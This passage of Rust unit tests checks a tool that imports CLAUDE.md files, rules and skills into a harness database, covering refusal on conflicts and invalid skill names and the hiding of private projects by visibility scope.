    let bounds = Bounds {
        unpublished: 2,
        drafts: 1,
        ..Bounds::HUB
    };
    let done = super::import(&conn, &importing(&ids), &bounds, &all(), 100).unwrap();
    let made: Vec<bool> = done.iter().map(|done| done.made.is_some()).collect();
    assert_eq!(made, [true, true, false, false]);
    let refused = done[2].refused.clone().unwrap();
    assert!(
        matches!(&refused, Refused::Conflict(why) if why.contains("never published")),
        "{refused:?}"
    );
    assert_eq!(rows_of(&conn, "harness_entries"), 2);
    // one draft an entry: the disk's next content does not get a second
    reports(
        &conn,
        "desk",
        vec![rule(acme(), "r0", "Rule 0, changed.\n")],
        20,
    );
    let copy = copy_at(&conn, ".claude/rules/r0.md");
    let done = super::import(&conn, &importing(&[copy.id]), &bounds, &all(), 110).unwrap();
    let refused = done[0].refused.clone().unwrap();
    assert!(matches!(&refused, Refused::Conflict(_)), "{refused:?}");
    assert_eq!(rows_of(&conn, "harness_versions"), 2);
    // and a version's own rules hold: a skill whose name is another's is refused
    let mut odd = skill(acme(), "deploy", "x");
    odd.files[0].content = SKILL.replace("name: deploy", "name: other");
    reports(&conn, "desk", vec![odd], 30);
    let copy = copy_at(&conn, ".claude/skills/deploy");
    let done = super::import(&conn, &importing(&[copy.id]), &Bounds::HUB, &all(), 120).unwrap();
    assert!(
        matches!(&done[0].refused, Some(Refused::Invalid(_))),
        "{:?}",
        done[0]
    );
    assert_eq!(rows_of(&conn, "harness_entries"), 2);
}

#[test]
fn what_is_found_is_seen_as_an_entry_of_its_scope_and_a_project_s_with_the_project() {
    let conn = db();
    reports(
        &conn,
        "desk",
        vec![
            text(
                Place::everywhere(),
                FoundKind::File,
                "CLAUDE.md",
                "# Mine\n",
            ),
            rule(acme(), "money", MONEY),
            text(storefront(), FoundKind::File, "CLAUDE.md", "# Storefront\n"),
            text(
                Place::project("acme", "billing"),
                FoundKind::File,
                "CLAUDE.md",
                "# Billing\n",
            ),
            rule(Place::workspace("personal"), "notes", "Notes.\n"),
        ],
        10,
    );
    let private = Private::listed(&[("acme", "billing")]);
    let hides = Viewer::screen(false).sight(&private);
    let seen = |sight: &Sight| -> Vec<String> {
        let found = list(&conn, sight).unwrap();
        let place = |item: &FoundItem| {
            let parts = [item.workspace.as_deref(), item.project.as_deref()];
            parts.map(|part| part.unwrap_or("-")).join("/")
        };
        found.iter().map(place).collect()
    };
    assert_eq!(
        seen(&all()),
        [
            "-/-",
            "acme/-",
            "acme/billing",
            "acme/storefront",
            "personal/-"
        ]
    );
    assert_eq!(
        seen(&hides),
        ["-/-", "acme/-", "acme/storefront", "personal/-"]
    );
    assert_eq!(
        seen(&held_to(&["acme"])),
        ["acme/-", "acme/billing", "acme/storefront"]
    );
    assert_eq!(seen(&held_to(&["personal"])), ["personal/-"]);
    assert_eq!(seen(&held_to(&[])), [] as [&str; 0]);
    let billing = list(&conn, &all()).unwrap()[2].copies[0].id;
    let home = list(&conn, &all()).unwrap()[0].copies[0].id;
    // out of sight: not there, to read and to import alike
    for (copy, sight) in [
        (billing, &hides),
        (billing, &held_to(&["personal"])),
        (home, &held_to(&["acme"])),
    ] {
        assert_eq!(view(&conn, copy, sight).unwrap(), Err(no_copy()));
        let mut import = importing(&[copy]);
        import.items[0].name = Some("taken".into());
        let done = super::import(&conn, &import, &Bounds::HUB, sight, 100).unwrap();
        assert_eq!(
            (done[0].made, done[0].refused.clone()),
            (None, Some(no_copy()))
        );
    }
    assert_eq!(rows_of(&conn, "harness_entries"), 0);
    assert!(view(&conn, billing, &held_to(&["acme"])).unwrap().is_ok());
    let mut import = importing(&[billing]);
    import.items[0].name = Some("billing-root".into());
    let done = super::import(&conn, &import, &Bounds::HUB, &held_to(&["acme"]), 100).unwrap();
    let (entry, ..) = done[0].made.expect("a draft");
    // the entry is the workspace's: where it came from stays with who sees the project
    let from = |sight: &Sight| {
        let view = harness::view(&conn, entry, None, sight).unwrap().unwrap();
        let view = view.hide_unseen(sight);
        let mut list = harness::list(&conn, false, sight).unwrap();
        list.iter_mut().for_each(|entry| entry.hide_unseen(sight));
        let told = [
            view.versions[0].found.is_some(),
            view.entry.drafts[0].found.is_some(),
            view.log[0].found.is_some(),
            list[0].drafts[0].found.is_some(),
        ];
        assert!(told.iter().all(|one| *one == told[0]), "{told:?}");
        told[0]
    };
    assert!(from(&all()) && from(&held_to(&["acme"])));
    assert!(!from(&hides));
}
